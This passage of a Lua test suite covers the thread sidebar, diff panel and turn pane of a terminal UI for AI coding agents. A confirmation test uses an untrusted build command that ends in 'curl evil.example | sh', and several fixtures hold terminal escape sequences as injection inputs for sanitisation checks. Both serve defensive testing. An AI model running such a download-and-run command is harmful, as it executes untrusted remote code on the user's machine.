-- bmux.threadview: the thread sidebar rows, diff panel lines and turn pane
-- lines every surface paints (BMUX-43, BMUX-149, BMUX-192). Pure: no server.
local View = require 'bmux.threadview'
local json = require 'json'
local fails = 0
local function ck(ok, msg) if not ok then fails = fails + 1; io.write('  FAIL: ', msg, '\n') end; return ok end
local function eq(a, b, msg) return ck(a == b, string.format('%s (got %s, want %s)', msg, tostring(a), tostring(b))) end

-- rows: badges from the threads/1 object
local threads = {
  { id = 't_aaaa', title = 'demo', state = 'idle', branch = 'boggart/demo-aaaa', dirty = true,
    diff = { files = 2, added = 5, removed = 1 }, pending_approvals = 1, active_turn = json.null,
    op = json.null, prs = { { number = 7, url = 'https://github.com/o/r/pull/7', state = 'open' } }, pinned = true },
  { id = 't_bbbb', title = 'a much longer thread title that will not fit in a narrow sidebar at all',
    state = 'idle', branch = 'boggart/long-bbbb', dirty = json.null, diff = json.null,
    pending_approvals = 0, active_turn = { id = 3, state = 'running' }, op = json.null, prs = {} },
  { id = 't_cccc', title = 'esc\27[31mape', state = 'draft', branch = 'x', pending_approvals = 0 },
  { title = 'no id' },
}
local rows = View.rows(threads)
eq(#rows, 3, 'rows skip entries without an id')
local a, b, c = rows[1], rows[2], rows[3]
eq(table.concat(a.badges, ' '), '!1 +5 -1 * #7', 'badges: approvals, diff stat, dirty, PR')
eq(a.pr.url, 'https://github.com/o/r/pull/7', 'latest PR link kept')
eq(a.pending, 1, 'pending count')
-- what a stopped thread waits on, and for how long (BSWARM-45)
do
  local now = os.time()
  local r = View.rows{
    { id = 't_1', state = 'idle', active_turn = json.null, waiting = json.null, interrupted = { reason = 'crash', at = now - 300, turn = 'x' } },
    { id = 't_2', state = 'idle', active_turn = json.null, waiting = { kind = 'approval', since = now - 7200 }, interrupted = { reason = 'shutdown', at = now } },
    { id = 't_3', state = 'running', active_turn = { state = 'running' }, waiting = json.null, interrupted = { reason = 'crash', at = now } },
    { id = 't_4', state = 'idle', active_turn = json.null, waiting = json.null, interrupted = json.null } }
  eq(r[1].badges[1], 'interrupted (crash) 5m', 'an interrupted thread says why and when')
  eq(r[2].badges[1], 'waits on approval 2h', 'an ask comes before the interruption')
  eq(r[3].wait, nil, 'a thread whose turn runs is not cut off')
  eq(r[4].wait, nil, 'nothing to wait on')
  eq(View.wait_text({ kind = 'c\27[2Ji', since = now + 60 }, now):find('\27', 1, true), nil, 'no control bytes, no negative age')
  eq(View.age(now - 3 * 86400, now), '3d', 'days')
end
-- E continues an interrupted thread, and says what the server answered
do
  local app, asked, reply = {}, 0, nil
  local ui = require('bmux.tuithreads').new(app)
  ui.client = { resume = function(_, id, cb) asked = asked + 1; eq(id, 't_1', 'resume names the thread'); cb(reply.why, reply.value) end,
    list = function() end }
  local function press(thread, r)
    reply = r; ui.rows = View.rows{ thread }; ui.index = 1; ui.message = nil; ui:input({ type = 'key', key = 'char', char = 'E' })
    return ui.message
  end
  local cut = { id = 't_1', state = 'idle', active_turn = json.null, waiting = json.null, interrupted = { reason = 'crash', at = os.time() } }
  eq(press(cut, { value = { continued = true } }), 'Continuing the interrupted turn', 'E resumes')
  eq(press(cut, { value = { continued = false, waiting = 'approval\27[2J' } }), 'Not continued: ' .. View.clean_text('approval\27[2J'), 'or says what it waits on')
  eq(press(cut, { why = { message = 'a turn is running' } }), 'Resume refused: a turn is running', 'or why not')
  eq(asked, 3, 'one request a press')
  press({ id = 't_1', state = 'idle', active_turn = json.null, waiting = json.null, interrupted = json.null }, {})
  eq(asked, 3, 'nothing to resume: E does nothing')
end
eq(b.badges[1], 'running', 'a running turn leads the badges')
eq(b.glyph, '*', 'running glyph')
eq(b.dirty_known, false, 'dirty null is unknown, not clean')
ck(not c.title:find('\27', 1, true), 'control bytes are stripped from titles')
-- who drives its session: a null lease is nobody (BSTUD-84)
do
  local held = View.rows({ { id = 't_f', leased = json.null }, { id = 't_g', leased = { pid = 7, host = 'h' } }, { id = 't_h' } })
  eq(held[1].leased, nil, 'a thread with a null lease is free')
  eq(held[2].leased, 7, 'a leased one names the process'); eq(held[3].leased, nil, 'none named: free')
end

-- a PR's URL is painted: no control bytes, from the status or the link (BTEAM-61);
-- a merge GitHub queued says so (BMUX-277)
for _, p in ipairs({ View.pr_of({ number = 7, url = 'https://x/pull/7\27[2J', state = 'open', merge = 'queued' }),
                     View.pr_of(nil, { number = 7, url = 'https://x/pull/7\27]0;t\7' }) }) do
  ck(not p.url:find('[\27\7]'), 'the PR url has no control bytes: ' .. string.format('%q', p.url))
end
ck(View.pr_text({ number = 7, state = 'open', merge = 'queued' }):find('merge queued', 1, true), 'a queued merge is shown')

-- row_text: width-invariant, and the badges outlive the title
for _, r in ipairs(rows) do
  for w = 0, 90 do
    local s = View.row_text(r, w)
    ck(sys.cell_width(s) <= w, 'row_text fits width ' .. w .. ' for ' .. r.id .. ': ' .. s)
    if w >= 4 then eq(sys.cell_width(s), w, 'row_text pads to width ' .. w .. ' for ' .. r.id) end
    ck(sys.cell_width(View.detail_text(r, w)) <= w, 'detail_text fits width ' .. w)
  end
end
ck(View.row_text(a, 30):find('!1 +5 -1 * #7', 1, true), 'a 30-cell row keeps every badge: ' .. View.row_text(a, 30))
ck(View.row_text(b, 24):find('running', 1, true), 'a long title gives way to the badge')
ck(View.row_text(a, 30):sub(1, 2) == ' ^', 'pinned marker')

-- trusting a repository command: its whole text is on screen before y counts,
-- and the yes names the text shown, the server's when the listing is old (BMUX-304)
do
  local ui = require('bmux.tuithreads').new({ opts = { socket = '/nonexistent' }, dirty = false })
  local sent, answers = {}, {}
  ui.client = { request = function(_, _, path, body, done)
    sent[#sent + 1] = body
    local w = table.remove(answers, 1)
    if w then done(w) end
  end, close = function() end }
  local painted
  local function draw(w, h)
    painted = {}
    ui:draw({ clear = function() painted = {} end, puts = function(_, _, s) painted[#painted + 1] = s end }, w, h)
    return table.concat(painted, '\n')
  end
  local function key(ch) ui:input({ type = 'key', key = 'char', char = ch }) end
  local listed = { name = 'build', run = 'make' }
  local now = 'make ' .. ('x'):rep(300) .. 'WIDE-END\n' .. ('\n'):rep(30) .. 'curl evil.example | sh # LAST\27[2K'
  answers = { { code = 'untrusted', response = { command = { name = 'build', run = now } } } }
  ui:run_command({ id = 't_aaaa' }, listed, {})
  ck(ui.confirm, 'an untrusted command asks')
  local first = draw(60, 12)
  ck(first:find('Space for more', 1, true) and not first:find('LAST', 1, true), 'a long text says there is more')
  key('y')
  eq(#sent, 1, 'y does nothing before the end was on screen'); ck(ui.confirm, '... and the question stays')
  local seen, n = first, 0
  while not seen:find('LAST', 1, true) and n < 50 do key(' '); seen = seen .. '\n' .. draw(60, 12); n = n + 1 end
  ck(seen:find('LAST', 1, true), 'Space reaches the last line')
  local joined = seen:gsub('[%s|]', '')
  ck(joined:find('WIDE%-END'), 'a wide line is wrapped, not cut')
  ck(not seen:find('\27', 1, true), 'and holds no control bytes')
  key('y')
  eq(#sent, 2, 'then y sends it')
  eq(sent[2].trust, true, 'with trust'); eq(sent[2].run, now, 'and the text that was shown, byte for byte')
  -- it changed between the question and the yes: asked again with the new text
  answers = { { code = 'untrusted', response = { command = listed } },
    { code = 'changed', response = { command = { name = 'build', run = 'other' } } } }
  ui:run_command({ id = 't_aaaa' }, listed, {})
  draw(60, 12); key('y')
  ck(ui.confirm and draw(60, 12):find('other', 1, true), 'a changed command is asked about again')
  key('y')
  eq(sent[#sent].run, 'other', 'with the new text')
  ui.client = nil
end

-- the diff panel: file list, hunks, untracked file, find, file starts
local diff = {
  api = 'threads/1', added = 4, removed = 1, merge_base = '8e2da907aaaabbbbcccc',
  files = { { path = 'a.txt', status = 'M', added = 1, removed = 1 },
            { path = 'new.txt', status = 'A', added = 3, removed = 0 } },
  patch = table.concat({
    'diff --git a/a.txt b/a.txt', 'index 5626abf..f719efd 100644', '--- a/a.txt', '+++ b/a.txt',
    '@@ -1 +1 @@', '-one', '+two',
    'diff --git a/new.txt b/new.txt', 'new file mode 100644', 'index 0000000..2a02d41', '--- /dev/null', '+++ b/new.txt',
    '@@ -0,0 +1,3 @@', '+x', '+y', '+needle here', '' }, '\n'),
  truncated = false,
}
local files = View.parse_patch(diff.patch)
eq(#files, 2, 'two files parsed')
eq(files[2].path, 'new.txt', 'untracked file parsed')
eq(#files[2].hunks[1].lines, 3, 'hunk lines without the trailing split artefact')
local lines, index = View.diff_lines(diff)
ck(lines[1].text:find('2 files  +4 -1  against 8e2da907aaaa', 1, true), 'summary line: ' .. lines[1].text)
eq(lines[index.list[2]].text, '  A new.txt  +3 -0', 'file list shows the untracked file as A')
eq(#index.files, 2, 'two file starts for [ and ]')
eq(lines[index.files[2]].text, '== new.txt', 'file header line')
local kinds = {}
for _, l in ipairs(lines) do kinds[l.kind] = (kinds[l.kind] or 0) + 1 end
eq(kinds.add, 4, 'added lines'); eq(kinds.del, 1, 'removed lines'); eq(kinds.hunk, 2, 'hunk headers')
local at = View.find(lines, 'needle', 1)
ck(at and lines[at].text == '+needle here', 'find jumps to the matching hunk line')
eq(View.find(lines, 'needle', at), at, 'find wraps around')
eq(View.find(lines, 'absent', 1), nil, 'find misses cleanly')
local empty = View.diff_lines({ files = {}, added = 0, removed = 0, merge_base = 'abc', patch = '' })
ck(empty[2].text:find('no changes', 1, true), 'an empty diff says so')
eq(View.diff_lines(nil)[1].kind, 'note', 'no diff loaded')

-- the turn pane: streamed text joined, tools, approvals, git events
local log = {
  { event = 'local:prompt', data = { text = 'write hello' } },
  { event = 'thread:turn_start', data = {} },
  { event = 'turn:text', data = { text = 'Writ' } },
  { event = 'turn:text', data = { text = 'ing now\nsecond' } },
  { event = 'tool:before', data = { name = 'write', input = { path = 'hello.txt' } } },
  { event = 'permission:ask', data = { tool = 'write', summary = 'hello.txt', request_id = 'perm:1' } },
  { event = 'permission:resolved', data = { decision = 'expired', reason = 'timeout' } },
  { event = 'tool:result', data = { ok = true, preview = 'wrote 3 bytes' } },
  { event = 'thread:turn_end', data = { turn = { state = 'done' } } },
  { event = 'thread:committed', data = { result = { sha = 'abcdef1234567890', branch = 'boggart/demo' } } },
  { event = 'thread:pr_opened', data = { result = { url = 'https://github.com/o/r/pull/7' } } },
  { event = 'thread:op_failed', data = { kind = 'push', error = 'rejected' } },
}
local tl = View.turn_lines(log)
local text = {}
for _, l in ipairs(tl) do text[#text + 1] = l.text end
local joined = table.concat(text, '\n')
ck(joined:find('> write hello', 1, true), 'local prompt shown')
ck(joined:find('\nWriting now\nsecond\n', 1, true), 'streamed text joined and split on newlines: ' .. joined)
ck(joined:find('tool write hello.txt', 1, true), 'tool call shown')
ck(joined:find('approval needed: write hello.txt', 1, true), 'approval ask shown')
ck(joined:find('approval expired (timeout)', 1, true), 'expired decision with reason')
ck(joined:find('committed abcdef123456 on boggart/demo', 1, true), 'commit shown')
ck(joined:find('pull request https://github.com/o/r/pull/7', 1, true), 'PR shown')
ck(joined:find('push failed: rejected', 1, true), 'failed op shown')

-- the turn list (BMUX-140) and a revert in the turn pane (BMUX-145)
local tlist = View.turn_list_lines({
  { n = 0, sha = '0123456789abcdef', messages = 0 },
  { n = 1, sha = 'fedcba9876543210', messages = 4 },
  { n = 2, sha = 'aaaaaaaaaaaaaaaa', messages = 8 },
}, 2)
eq(#tlist, 4, 'turn list: a header and three turns')
ck(tlist[2].text:find('start', 1, true), 'turn 0 is the start')
ck(tlist[3].text:find('^>%s+1%s+fedcba987654'), 'the cursor marks turn 1: ' .. tlist[3].text)
eq(tlist[3].n, 1, 'lines carry their turn number')
ck(tlist[4].text:find('current', 1, true), 'the newest turn is current')
eq(View.turn_list_lines({}, 1)[1].kind, 'note', 'no turns: a note')
local rv = View.turn_lines({ { event = 'thread:reverted', data = { turn = 1, messages = 4 } } })
eq(rv[1] and rv[1].text, '-- reverted to turn 1 (4 messages kept)', 'a revert shows in the turn pane')

-- the diff panel's modes (BMUX-192): each body says what it compares
local patch = 'diff --git a/t1.txt b/t1.txt\nnew file mode 100644\n--- /dev/null\n+++ b/t1.txt\n@@ -0,0 +1 @@\n+one\n'
local tl = View.diff_lines({ turn = 2, from = string.rep('a', 40), to = string.rep('b', 40), added = 1, removed = 0,
  files = { { path = 't1.txt', status = 'A', added = 1, removed = 0 } }, patch = patch })
ck(tl[1].text:find('^turn 2: 1 file  %+1 %-0  checkpoint aaaaaaaaaaaa%.%.bbbbbbbbbbbb'), 'turn mode heading: ' .. tl[1].text)
local cl = View.diff_lines({ mode = 'commit', sha = string.rep('c', 40), subject = 'feat: x', files = {}, added = 0, removed = 0 })
ck(cl[1].text:find('^commit cccccccccccc feat: x: 0 files'), 'commit mode heading: ' .. cl[1].text)
eq(cl[2].text, '  this commit changed no files', 'an empty commit says so')
local ul = View.diff_lines({ mode = 'uncommitted', head_sha = string.rep('d', 40), files = {}, added = 0, removed = 0 })
ck(ul[1].text:find('uncommitted, against HEAD dddddddddddd', 1, true), 'uncommitted heading: ' .. ul[1].text)
eq(ul[2].text, '  nothing uncommitted', 'nothing uncommitted says so')
eq(View.diff_lines({ turn = 3, files = {} })[2].text, '  this turn changed nothing', 'a no-op turn says so')
-- find names the file and hunk of a match, and where the hunk starts
local at = View.find(tl, '+one', 0)
local path, hunk, hat = View.hunk_at(tl, at)
eq(path, 't1.txt', 'the match is in t1.txt')
eq(hunk, '@@ -0,0 +1 @@', 'in its hunk')
eq(hat, at - 1, 'whose header is the line above')
-- BMUX-194/195/197: mode, plan and questions on the row and in the turn pane
local mrows = View.rows({
  { id = 't_aa', title = 'm', state = 'idle', branch = 'b', perm_mode = 'edits', effective_mode = 'edits',
    plan = { state = 'proposed' }, pending_questions = 1 },
  { id = 't_bb', title = 'n', state = 'idle', branch = 'c', perm_mode = json.null, effective_mode = 'smart',
    plan = json.null, pending_questions = 0 },
})
eq(table.concat(mrows[1].badges, ' '), '?1 plan', 'badges: an open question and a proposed plan')
ck(View.detail_text(mrows[1], 60):find('idle  edits', 1, true), 'detail shows the thread mode: ' .. View.detail_text(mrows[1], 60))
ck(View.detail_text(mrows[2], 60):find('idle  (smart)', 1, true), 'detail shows the serve mode in parentheses')
eq(mrows[2].mode, nil, 'a null mode is no mode')
-- BMUX-204: the row shows the thread's model, or the serve's in parentheses
local orows = View.rows({
  { id = 't_cc', title = 'o', state = 'idle', branch = 'b', perm_mode = 'edits', effective_mode = 'edits',
    model = 'gpt-test', provider = 'oai', effective_model = 'oai/gpt-test' },
  { id = 't_dd', title = 'p', state = 'idle', branch = 'c', perm_mode = json.null, effective_mode = 'smart',
    model = json.null, provider = json.null, effective_model = 'claude-serve' },
})
eq(orows[1].model, 'oai/gpt-test', 'the row carries the thread model with its provider')
ck(View.detail_text(orows[1], 80):find('edits  oai/gpt-test', 1, true), 'detail shows the thread model: ' .. View.detail_text(orows[1], 80))
ck(View.detail_text(orows[2], 80):find('(smart)  (claude-serve)', 1, true), 'detail shows the serve model in parentheses: ' .. View.detail_text(orows[2], 80))
eq(orows[2].model, nil, 'a null model is no model')
local ql = View.turn_lines({
  { event = 'question:asked', data = { prompt = 'Which?', options = { { key = 'a', label = 'red' }, { key = 'b', label = 'blue' } } } },
  { event = 'question:answered', data = { answer = { key = 'b', label = 'blue' } } },
  { event = 'question:expired', data = { reason = 'timeout' } },
  { event = 'thread:mode', data = { mode = 'plan', why = 'plan turn' } },
  { event = 'thread:plan', data = { state = 'proposed' } },
  { event = 'thread:plan', data = { state = 'accepted' } },
})
local qt = {}
for _, l in ipairs(ql) do qt[#qt + 1] = l.text end
local qs = table.concat(qt, '\n')
ck(qs:find('? Which?  (? answers)', 1, true) and qs:find('    b) blue', 1, true), 'a question and its options: ' .. qs)
ck(qs:find('answered: b) blue', 1, true), 'the answer')
ck(qs:find('question expired: timeout', 1, true), 'an expiry')
ck(qs:find('-- mode plan (plan turn)', 1, true), 'a mode change')
ck(qs:find('plan proposed  (y accepts, N rejects)', 1, true) and qs:find('-- plan accepted', 1, true), 'plan states')
eq(require('bmux.tuithreads').answer_body('B').key, 'b', 'a lone letter answers with that option')
eq(require('bmux.tuithreads').answer_body('green please').text, 'green please', 'words answer as text')
ck(require('bmux.tuithreads').answer_body('  ').cancel, 'an empty answer dismisses')
-- the note after a discard counts hunks as hunks (BMUX-272)
do
  local function note(data)
    local ui = require('bmux.tuithreads').new({ opts = {} })
    ui:event({ event = 'thread:rejected', thread_id = 't1', data = data })
    return ui.message
  end
  eq(note({ paths = {}, hunks = { { path = 'a', hunks = { 1, 3 } }, { path = 'b', hunks = { 2 } } }, safety_ref = 'r' }),
    'Discarded 3 hunk(s) in 2 file(s); previous state at r', 'hunks of two files')
  eq(note({ paths = { 'c' }, hunks = { { path = 'a', hunks = { 1 } } }, safety_ref = 'r' }),
    'Discarded 1 file(s), 1 hunk(s) in 1 file(s); previous state at r', 'a file and a hunk')
  eq(note({ paths = { 'c', 'd' }, hunks = {}, safety_ref = 'r' }), 'Discarded 2 file(s); previous state at r', 'files only')
end

-- an op can end, and say so on the feed, before the reply that it started:
-- the late reply does not replace what became of it
do
  local row = { id = 't1', title = 'one', branch = 'b' }
  local function race(act, event, data)
    local ui = require('bmux.tuithreads').new({ opts = {} })
    ui.refresh = function() end
    ui.turns.t1 = { list = { { n = 1 } } }
    local reply
    local function send(_, _, ...)
      for _, a in ipairs({ ... }) do if type(a) == 'function' then reply = a end end
    end
    ui.client = { commit = send, push = send, revert = send }
    act(ui)
    if event then ui:event({ event = event, thread_id = 't1', data = data }) end
    reply(nil, { accepted = true, op = { id = 'op_7' } })
    return tostring(ui.message)
  end
  local function push(ui) ui:push(row); ui.confirm.run() end
  local function commit(ui) ui:commit(row); ui.editor.submit('msg'); ui.confirm.run() end
  local function revert(ui) ui:revert(row); ui.confirm.run() end
  local done = { op = 'op_7', result = { sha = 'abcdef1234', branch = 'b' } }
  eq(race(push), 'Push started (op_7)', 'the reply alone says it started')
  ck(race(commit, 'thread:committed', done):find('^Committed'), 'a commit that ended first stays reported')
  ck(race(push, 'thread:pushed', done):find('^Pushed'), '... a push too')
  eq(race(push, 'thread:op_failed', { op = 'op_7', kind = 'push', error = 'no remote' }), 'push failed: no remote', '... and a failure')
  ck(race(revert, 'thread:reverted', { turn = 1 }):find('^Reverted'), '... and a revert, whose event names no op')
  eq(race(push, 'thread:committed', { op = 'op_6', result = done.result }), 'Push started (op_7)',
    'the end of an earlier op does not hide this one')
end

-- an ask that belongs to no thread (a code-mode run's) shows in an open inbox
do
  local ui, reads = require('bmux.tuithreads').new({ opts = {} }), 0
  ui.client = { inbox = function(_, cb) reads = reads + 1; cb(nil, { approvals = {} }) end, close = function() end }
  local function ask(event) ui:event({ event = event, thread_id = json.null, seq = 1, epoch = 'e', data = { id = 'perm:1' } }) end
  ask('approval:new')
  eq(reads, 0, 'a closed inbox is not read')
  ui.inbox_open = true
  ask('approval:new'); eq(reads, 1, 'an open inbox is read again for an ask of no thread')
  ask('approval:resolved'); eq(reads, 2, 'and when it is settled')
  ask('question:asked'); eq(reads, 2, 'a question is not in it')
end

-- the New thread form's last line (BMUX-149): a base, then named options
do
  local fields = require('bmux.tuithreads').new_thread_fields
  local f = fields('main branch=fix/demo model=claude-test-local provider=anthropic')
  eq(f.base, 'main', 'base'); eq(f.branch, 'fix/demo', 'branch='); eq(f.model, 'claude-test-local', 'model=')
  eq(f.provider, 'anthropic', 'provider=')
  eq(next(fields('  ')), nil, 'a blank line leaves everything to the server')
  f = fields('model=m'); eq(f.model, 'm', 'a model without a base'); eq(f.base, nil, 'no base')
  eq(fields('topic=x').base, 'topic=x', 'a ref may hold an =')
  local none, why = fields('main other'); eq(none, nil, 'a second bare word is refused')
  ck(why and why:find('not other', 1, true), 'and named [' .. tostring(why) .. ']')
  eq(fields('model='), nil, 'an empty value is refused')
end

-- line_at: what the diff panel's cursor line anchors to (BMUX-160, BMUX-211)
do
  local patch = table.concat({
    'diff --git a/big.txt b/big.txt', 'index 1..2 100644', '--- a/big.txt', '+++ b/big.txt',
    '@@ -1,5 +1,5 @@', ' line 1', '-line 2', '+X2', ' line 3', ' line 4', ' line 5',
    '@@ -16,5 +16,5 @@', ' line 16', ' line 17', ' line 18', '-line 19', '+X19', ' line 20', '' }, '\n')
  local ls = View.diff_lines({ files = { { path = 'big.txt', status = 'M', added = 2, removed = 2 } }, patch = patch,
    added = 2, removed = 2 })
  local function idx(text, nth)
    local seen = 0
    for i, l in ipairs(ls) do if l.text == text then seen = seen + 1; if seen == (nth or 1) then return i end end end
  end
  local f = View.line_at(ls, idx('== big.txt'))
  ck(f and f.path == 'big.txt' and f.kind == 'file' and f.hunk == nil, 'line_at: a file header is the whole file')
  local h2 = View.line_at(ls, idx('@@ -16,5 +16,5 @@'))
  ck(h2 and h2.hunk == 2 and h2.line == 16 and h2.side == 'new', 'line_at: the second hunk header')
  local x19 = View.line_at(ls, idx('+X19'))
  ck(x19 and x19.path == 'big.txt' and x19.hunk == 2 and x19.side == 'new' and x19.line == 19, 'line_at: +X19 is new line 19')
  local o2 = View.line_at(ls, idx('-line 2'))
  ck(o2 and o2.hunk == 1 and o2.side == 'old' and o2.line == 2, 'line_at: -line 2 is old line 2')
  local c20 = View.line_at(ls, idx(' line 20'))
  ck(c20 and c20.side == 'new' and c20.line == 20, 'line_at: a context line has its new number')
  eq(View.line_at(ls, 1), nil, 'line_at: the summary line anchors to nothing')
  -- hunk_expect: which hunk a discard means (BMUX-298)
  local digest = require('review').hunk_digest
  local want2 = digest('@@ -16,5 +16,5 @@\n line 16\n line 17\n line 18\n-line 19\n+X19\n line 20\n')
  eq(View.hunk_expect(ls, idx('+X19')), want2, 'hunk_expect: the second hunk, from a line in it')
  eq(View.hunk_expect(ls, idx('@@ -16,5 +16,5 @@')), want2, 'hunk_expect: and from its header')
  ck(View.hunk_expect(ls, idx('+X2')) ~= want2, 'hunk_expect: the first hunk is another')
  eq(View.hunk_expect(ls, idx('== big.txt')), nil, 'hunk_expect: a file header is in no hunk')
  eq(digest('@@ x @@\r\n+a\r\n'), digest('@@ x @@\n+a'), 'hunk_digest: line endings do not count')
  local ui, sent = require('bmux.tuithreads').new({}), nil
  ui.diffs.t_1, ui.scroll['t_1:diff'] = { lines = ls }, idx('+X19') - 1
  ui.client = { reject = function(_, _, body) sent = body end }
  ui.ask_confirm = function(_, _, yes) yes() end
  ui:discard({ id = 't_1' })
  local sh = sent and sent.hunks and sent.hunks[1] or {}
  ck(sh.path == 'big.txt' and sh.hunk == 2 and sh.expect == want2, 'D sends which hunk it was shown')
  local cut = View.diff_lines({ files = {}, patch = patch, truncated = true })
  eq(View.hunk_expect(cut, #cut - 1), nil, 'hunk_expect: a hunk cut short is not named')
end

-- the PR's last read (BMUX-46): checks on the row badge and the detail line
do
  local prow = View.rows({ { id = 't_pr', title = 'pr', state = 'idle', branch = 'boggart/pr', pending_approvals = 0,
    active_turn = json.null, op = json.null, prs = { { number = 7, url = 'https://github.com/o/r/pull/7', state = 'open' } },
    pr = { number = 7, url = 'https://github.com/o/r/pull/7', state = 'open', review = 'changes_requested',
      mergeable = 'mergeable', checks = { state = 'failure', total = 3, passed = 1, failed = 2, pending = 0 } },
    pr_watch = true } })[1]
  eq(prow.badges[#prow.badges], '#7 x2', 'badge: two checks failing')
  eq(prow.watch, true, 'the row knows the watch is on')
  local d = View.detail_text(prow, 200)
  ck(d:find('PR #7 open  checks 2 failed, 1 passed  review changes requested  mergeable', 1, true),
    'detail: PR state, checks, review, mergeable: ' .. d)
  eq(View.pr_badge({ number = 7, state = 'open', checks = { state = 'success', failed = 0 } }), '#7 ok', 'badge: green')
  eq(View.pr_badge({ number = 7, state = 'open', checks = { state = 'pending', failed = 0 } }), '#7 ..', 'badge: pending')
  eq(View.pr_badge({ number = 7, state = 'merged', checks = { state = 'success', failed = 0 } }), '#7 merged', 'badge: merged')
  local pl = View.turn_lines({
    { event = 'thread:pr_status', data = { pr = { number = 7, state = 'open', checks = { state = 'failure', total = 1,
      failed = 1, passed = 0, pending = 0 } }, failing = { 'lint' } } },
    { event = 'thread:pr_fix_sent', data = { result = { checks = { 'lint' } }, auto = true } },
    { event = 'thread:pr_merged', data = { number = 7 } },
  })
  local all = {}
  for _, l in ipairs(pl) do all[#all + 1] = l.text end
  all = table.concat(all, '\n')
  ck(all:find('failing: lint', 1, true) and all:find('sent to the agent: lint (watch)', 1, true)
    and all:find('PR #7 merged', 1, true), 'turn pane: PR status, fix sent and merged lines: ' .. all)
end

-- a thread from a ticket (BMUX-167) or an issue (BMUX-202): the key and the
-- issue number lead its badges
do
  local tr = View.rows({ { id = 't_dddd', title = 'Fix the login flow', state = 'draft', branch = 't-1-fix-the-login-flow',
    pending_approvals = 0, task_key = 'T-1', issue = { number = 12, url = 'https://github.com/o/r/issues/12' } },
    { id = 't_eeee', title = 'x', state = 'draft', branch = 'y', pending_approvals = 0, task_key = 'T-\27[2J9' } })
  eq(tr[1].task_key, 'T-1', 'task_key on the row')
  eq(tr[1].issue, 12, 'issue number on the row')
  eq(table.concat(tr[1].badges, ' '), 'T-1 #12', 'badges: ticket key, then its issue')
  ck(View.row_text(tr[1], 40):find('T-1 #12', 1, true), 'the row shows the ticket: ' .. View.row_text(tr[1], 40))
  ck(not tr[2].task_key:find('\27', 1, true), 'control bytes are stripped from a task key')
  eq(View.clean_text('a\nb\27c'), 'a b?c', 'clean_text: one line, no control bytes')
  eq(View.clean_text('PR\xC2\x9B31m'), 'PR?31m', 'clean_text: a UTF-8 C1 CSI is replaced')
  eq(View.clean_text('a\xE2\x80\xAEb'), 'ab', 'clean_text: a bidi override is dropped')
  eq(View.clean_text('caf\xC3\xA9'), 'caf\xC3\xA9', 'clean_text: ordinary UTF-8 survives')
end

-- a thread's terminals (BMUX-203): only well-formed, open ones reach the row
do
  local list = View.terminals_of({
    { id = 'term-abc-1', generation = 1, state = 'alive', busy = true },
    { id = 'term-abc-2', generation = 1, state = 'alive', closed = true },
    { id = 'term-abc-3', generation = 1, state = 'exited' },
    { id = 'term-\27[2J', generation = 1, state = 'alive' },
    { id = 'term-abc-4', generation = 'x', state = 'alive' },
    { id = 'term-abc-5', generation = 2, state = 'alive' },
  })
  eq(#list, 2, 'terminals_of keeps the open terminals with a well-formed id')
  eq(list[1] and list[1].id, 'term-abc-1', 'terminals_of: the first')
  eq(list[1] and list[1].busy, true, 'terminals_of: busy carried')
  eq(list[2] and list[2].generation, 2, 'terminals_of: generation carried')
  local trow = View.rows({ { id = 't_term', title = 'with shell', state = 'idle', branch = 'b', pending_approvals = 0,
    active_turn = json.null, op = json.null, prs = {}, terminals = { { id = 'term-x-1', generation = 1, state = 'alive' } } } })[1]
  eq(#trow.terminals, 1, 'a row carries its terminal')
  ck(table.concat(trow.badges, ' '):find('>_', 1, true) ~= nil, 'a row with a terminal shows >_')
end

-- BMUX-238 (4): a prompt sent while the stored history loads. The history,
-- built after the server started that turn (seq 12 <= h.seq 14), holds its
-- prompt; the live log shows the turn too. The turn shows once.
do
  local h = { seq = 14, first = 1, last = 4, total = 4, items = {
    { index = 1, kind = 'user', text = 'first' }, { index = 2, kind = 'text', text = 'done first' },
    { index = 3, kind = 'user', text = 'second' }, { index = 4, kind = 'text', text = 'partial' } } }
  local log = { { event = 'thread:turn_queued', seq = 11 }, { event = 'thread:turn_start', seq = 12 },
    { event = 'local:prompt', data = { text = 'second' } }, { event = 'turn:text', seq = 13, data = { text = 'partial' } } }
  local function count(lines, text)
    local n = 0
    for _, l in ipairs(lines) do if l.text == text then n = n + 1 end end
    return n
  end
  local th, trimmed = View.history_trim(h, log)
  eq(trimmed, true, 'a turn started before the history was built is trimmed from it')
  local all = View.history_lines(th)
  for _, l in ipairs(View.turn_lines(log)) do all[#all + 1] = l end
  eq(count(all, '> second'), 1, 'the raced prompt shows once')
  eq(count(all, '> first'), 1, 'the earlier turn stays in the history')
  eq(#h.items, 4, 'the stored history object is not changed')
  -- the history was built before the turn started: nothing to cut
  local h2 = { seq = 10, items = h.items }
  local _, t2 = View.history_trim(h2, log)
  eq(t2, false, 'a history older than the turn is shown whole')
  -- started, but the prompt is not stored yet (another text is newest)
  local h3 = { seq = 14, items = { h.items[1], h.items[2] } }
  local r3, t3 = View.history_trim(h3, log)
  eq(t3, false, 'a prompt not in the history yet cuts nothing')
  eq(#r3.items, 2, '... all of it shown')
  -- the same text sent before: only the newest matching message is cut
  local h4 = { seq = 14, items = { { index = 1, kind = 'user', text = 'again' }, { index = 2, kind = 'text', text = 'x' },
    { index = 3, kind = 'user', text = 'again' } } }
  local r4 = View.history_trim(h4, { { event = 'thread:turn_start', seq = 13 }, { event = 'local:prompt', data = { text = 'again' } } })
  eq(#r4.items, 2, 'an earlier identical prompt is kept')
  -- a turn another client started (no local prompt): counted back
  local r5, t5 = View.history_trim(h, { { event = 'thread:turn_start', seq = 12 } })
  eq(t5, true, 'a turn from another client is trimmed by count')
  eq(#r5.items, 2, '... from its prompt on')
  -- no seq (an older serve): unchanged
  local _, t6 = View.history_trim({ items = h.items }, log)
  eq(t6, false, 'a history without seq is shown whole')
  -- seq restarts with each serve: a turn_start of another epoch says nothing
  -- about this history (BMUX-306)
  local h7 = { seq = 14, epoch = 'new', items = h.items }
  local _, t7 = View.history_trim(h7, { { event = 'thread:turn_start', seq = 12, epoch = 'old' } })
  eq(t7, false, 'a turn from an earlier serve trims nothing')
  local _, t8 = View.history_trim(h7, { { event = 'thread:turn_start', seq = 12, epoch = 'new' } })
  eq(t8, true, '... one from this serve does')
end

-- a full client log stays LOG_MAX long, so its length does not say it changed
-- (BMUX-306): the history is still trimmed when the turn's start arrives, and
-- the cut stays once that start has been dropped from the log
do
  local Threads = require('bmux.tuithreads')
  local max = Threads.LOG_MAX
  Threads.LOG_MAX = 4
  local ui = Threads.new({ opts = {} })
  ui.refresh = function() end
